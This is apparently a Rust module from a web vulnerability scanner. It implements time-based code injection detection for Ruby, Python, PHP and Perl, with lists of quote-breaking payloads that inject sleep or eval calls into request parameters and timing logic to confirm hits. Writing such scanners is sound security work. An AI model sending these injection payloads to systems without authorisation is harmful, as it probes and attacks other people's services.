//! Time-based code injection (51467 `Zsn3.Zw` -> `Zwj_.Zq` / `ZJ`, payload
//! lists `Zfhw`, issue text `Zwu3` Ruby, `Zwug` Python, `Zwuf` PHP,
//! `Zwuj` Perl, `Zwvr` unidentified).

use super::{Outcome, Placed, Schedule, Sent, TimedSend, TimingConfig, render, test_payload};
use crate::scan::ScanSpeed;
use ScanSpeed::{Fast as F, Normal as N, Thorough as T};

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Lang {
    Ruby,
    Python,
    Php,
    Perl,
    Unidentified,
}

impl Lang {
    pub fn issue_name(self) -> &'static str {
        match self {
            Lang::Ruby => "Ruby code injection",
            Lang::Python => "Python code injection",
            Lang::Php => "PHP code injection",
            Lang::Perl => "Perl code injection",
            Lang::Unidentified => "Unidentified code injection",
        }
    }
    /// The noun in the timing sentence.
    pub fn noun(self) -> &'static str {
        match self {
            Lang::Ruby => "Ruby code",
            Lang::Python => "Python code",
            Lang::Php => "PHP code",
            Lang::Perl => "Perl code",
            Lang::Unidentified => "code",
        }
    }
    fn word(self) -> Option<&'static str> {
        match self {
            Lang::Ruby => Some("Ruby"),
            Lang::Python => Some("Python"),
            Lang::Php => Some("PHP"),
            Lang::Perl => Some("Perl"),
            Lang::Unidentified => None,
        }
    }
}

/// Where the value sits in the evaluated statement.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Quote {
    Double,
    Single,
    Interpolated,
    Unquoted,
}

impl Quote {
    /// `Zwuf.Zu`: an interpolated context reads as double-quoted.
    pub fn context(self) -> &'static str {
        match self {
            Quote::Double | Quote::Interpolated => "a double-quoted",
            Quote::Single => "a single-quoted",
            Quote::Unquoted => "an unquoted",
        }
    }
}

/// One code payload. An unquoted payload replaces the value and applies to
/// any value; the rest are appended and need a value that is not an integer.
#[derive(Clone, Copy, Debug)]
pub struct CodePayload {
    pub template: &'static str,
    pub lang: Lang,
    pub quote: Quote,
    pub speed: ScanSpeed,
}

impl CodePayload {
    /// As the SQL payloads (`Zuwd` / `Zuwg`): an unquoted payload only on
    /// an integer or date-like value, the rest only on any other value.
    /// Burp 52685 sends `eval(...)` to `id=1` and `'+eval(...)+'` to
    /// `q=abc` and to the path filename `item`, never the other way round
    /// (`qa/burp-captures-2026-12-11/timing-spot-check/`, runs 1 and 6).
    pub fn applies(&self, value: &str) -> bool {
        if self.quote == Quote::Unquoted {
            super::sql::value_is_integer(value) || super::sql::value_is_date_like(value)
        } else {
            !super::sql::value_is_integer(value)
        }
    }
    fn prefix<'a>(&self, value: &'a str) -> &'a str {
        if self.quote == Quote::Unquoted {
            ""
        } else {
            value
        }
    }
}

const fn p(speed: ScanSpeed, lang: Lang, quote: Quote, template: &'static str) -> CodePayload {
    CodePayload {
        template,
        lang,
        quote,
        speed,
    }
}

use Lang::{Perl, Php, Python, Ruby, Unidentified};
use Quote::{Double, Interpolated, Single, Unquoted};

pub static RUBY: &[CodePayload] = &[
    p(N, Ruby, Single, "'+sleep(%%.to_i)+'"),
    p(T, Ruby, Double, "\"+sleep(%%.to_i)+\""),
];

pub static PYTHON: &[CodePayload] = &[
    p(
        F,
        Python,
        Unquoted,
        "eval(compile('for x in range(1):\\n import time\\n time.sleep(%%)','a','single'))",
    ),
    p(
        N,
        Python,
        Single,
        "'+eval(compile('for x in range(1):\\n import time\\n time.sleep(%%)','a','single'))+'",
    ),
    p(
        T,
        Python,
        Double,
        "\"+eval(compile('for x in range(1):\\n import time\\n time.sleep(%%)','a','single'))+\"",
    ),
];

pub static PHP: &[CodePayload] = &[
    p(N, Php, Single, "'.sleep(hexdec(dechex(%%))).'"),
    p(T, Php, Unquoted, "sleep(hexdec(dechex(%%)))"),
    p(T, Php, Double, "\".sleep(hexdec(dechex(%%))).\""),
];

pub static PERL: &[CodePayload] = &[
    p(N, Perl, Single, "'.sleep(lc(%%)).'"),
    p(T, Perl, Unquoted, "sleep(lc(%%))"),
    p(T, Perl, Double, "\".sleep(lc(%%)).\""),
];

pub static UNIDENTIFIED: &[CodePayload] = &[
    p(F, Unidentified, Interpolated, "{${sleep(%%)}}"),
    p(N, Unidentified, Single, "'.sleep(%%).'"),
    p(T, Unidentified, Double, "\".sleep(%%).\""),
    p(T, Unidentified, Unquoted, "sleep(%%)"),
];

/// `Zfhw.ZY`: Python, Ruby, PHP, then Perl.
pub fn all_languages() -> impl Iterator<Item = &'static CodePayload> {
    PYTHON.iter().chain(RUBY).chain(PHP).chain(PERL)
}

/// `Zfhw.Zz`: the typed payloads that confirm which language a generic
/// payload reached, tried in this order.
pub fn confirm_variants(generic: &CodePayload) -> &'static [CodePayload] {
    static INTERP: &[CodePayload] = &[
        p(F, Ruby, Interpolated, "{${sleep(%%.to_i)}}"),
        p(F, Php, Interpolated, "{${sleep(hexdec(dechex(%%)))}}"),
        p(F, Perl, Interpolated, "{${sleep(lc(%%))}}"),
    ];
    static SINGLE: &[CodePayload] = &[
        p(N, Php, Single, "'.sleep(hexdec(dechex(%%))).'"),
        p(N, Perl, Single, "'.sleep(lc(%%)).'"),
    ];
    static DOUBLE: &[CodePayload] = &[
        p(T, Php, Double, "\".sleep(hexdec(dechex(%%))).\""),
        p(T, Perl, Double, "\".sleep(lc(%%)).\""),
    ];
    static UNQ: &[CodePayload] = &[
        p(T, Ruby, Unquoted, "sleep(%%.to_i)"),
        p(T, Php, Unquoted, "sleep(hexdec(dechex(%%)))"),
        p(T, Perl, Unquoted, "sleep(lc(%%))"),
    ];
    match generic.quote {
        Interpolated => INTERP,
        Single => SINGLE,
        Double => DOUBLE,
        Unquoted => UNQ,
    }
}

/// A confirmed time-based code injection.
pub struct CodeTimeHit<E> {
    pub payload: CodePayload,
    /// The attack payload as submitted (delay filled in).
    pub text: String,
    pub sent: Sent<E>,
}

fn try_list<'p, S: TimedSend>(
    s: &mut S,
    list: impl IntoIterator<Item = &'p CodePayload>,
    value: &str,
    speed: ScanSpeed,
    sched: &Schedule,
    cfg: &TimingConfig,
    mut on_hit: impl FnMut(&mut S, &CodePayload, Sent<S::Evidence>) -> Option<CodeTimeHit<S::Evidence>>,
) -> Outcome<CodeTimeHit<S::Evidence>> {
    for pl in list
        .into_iter()
        .filter(|p| p.speed <= speed && p.applies(value))
    {
        let mut placed = Placed {
            inner: &mut *s,
            prefix: pl.prefix(value),
        };
        match test_payload(&mut placed, pl.template, sched, cfg) {
            Outcome::Stopped => return Outcome::Stopped,
            Outcome::Miss => {}
            Outcome::Hit(sent) => {
                if let Some(hit) = on_hit(s, pl, sent) {
                    return Outcome::Hit(hit);
                }
            }
        }
    }
    Outcome::Miss
}

fn hit<E>(pl: &CodePayload, sched: &Schedule, cfg: &TimingConfig, sent: Sent<E>) -> CodeTimeHit<E> {
    CodeTimeHit {
        payload: *pl,
        text: render(pl.template, sched.attack.delay_s, cfg.encode_flags),
        sent,
    }
}

/// `Zwj_.ZJ` when an SQL injection was already found on the point (the
/// all-language list only), else `Zwj_.Zq`: Ruby, Python, then the
/// unidentified payloads, each hit narrowed to a language by one
/// control/attack pair per typed variant. An unidentified hit no variant
/// confirms is reported as unidentified. Burp then runs an SQL cross-check
/// over the SQL lists whose database is switched off; with every database
/// on (WebProbe has no per-database switch) that check sends nothing.
pub fn run_code_time_check<S: TimedSend>(
    s: &mut S,
    value: &str,
    speed: ScanSpeed,
    sched: &Schedule,
    cfg: &TimingConfig,
    sql_found: bool,
) -> Outcome<CodeTimeHit<S::Evidence>> {
    let direct = |_: &mut S, pl: &CodePayload, sent| Some(hit(pl, sched, cfg, sent));
    if sql_found {
        return try_list(s, all_languages(), value, speed, sched, cfg, direct);
    }
    for list in [RUBY, PYTHON] {
        match try_list(s, list, value, speed, sched, cfg, direct) {
            Outcome::Miss => {}
            other => return other,
        }
    }
    let mut stopped = false;
    let out = try_list(
        s,
        UNIDENTIFIED,
        value,
        speed,
        sched,
        cfg,
        |s, generic, sent| {
            for v in confirm_variants(generic) {
                let mut placed = Placed {
                    inner: &mut *s,
                    prefix: v.prefix(value),
                };
                let control = placed.send(
                    &render(v.template, sched.control.delay_s, cfg.encode_flags),
                    sched.timeout(&sched.control, cfg.baseline_ms),
                );
                let attack = placed.send(
                    &render(v.template, sched.attack.delay_s, cfg.encode_flags),
                    sched.timeout(&sched.attack, cfg.baseline_ms),
                );
                let (Some(c), Some(a)) = (control, attack) else {
                    stopped = true;
                    return None;
                };
                if sched.delayed_vs(&a.probe, &c.probe) {
                    return Some(hit(v, sched, cfg, a));
                }
            }
            Some(hit(generic, sched, cfg, sent))
        },
    );
    if stopped {
        return Outcome::Stopped;
    }
    out
}

/// The issue detail for a time-based code injection.
pub fn code_time_detail(
    lang: Lang,
    quote: Quote,
    point_bold: &str,
    point: &str,
    payload: &str,
    timing: &str,
) -> String {
    let lead = match lang.word() {
        Some(w) => format!(
            "The {point_bold} appears to be vulnerable to {w} code injection attacks. The submitted value appears to be placed into a dynamically evaluated {w} statement, within {} context.",
            quote.context()
        ),
        None => format!(
            "The {point_bold} appears to be vulnerable to code injection attacks. The submitted value appears to be placed into a dynamically evaluated statement, within {} context. Burp was unable to confirm precisely which server-side technology is being used, but it appears to be an interpreted language with similarities to Perl or PHP.",
            quote.context()
        ),
    };
    format!(
        "{lead}<br><br>The payload <b>{}</b> was submitted in the {point}. {timing}",
        super::payload_html(payload)
    )
}

#[cfg(test)]
#[path = "code_tests.rs"]
mod tests;

#[cfg(test)]
#[path = "code_lab_tests.rs"]
mod lab_tests;
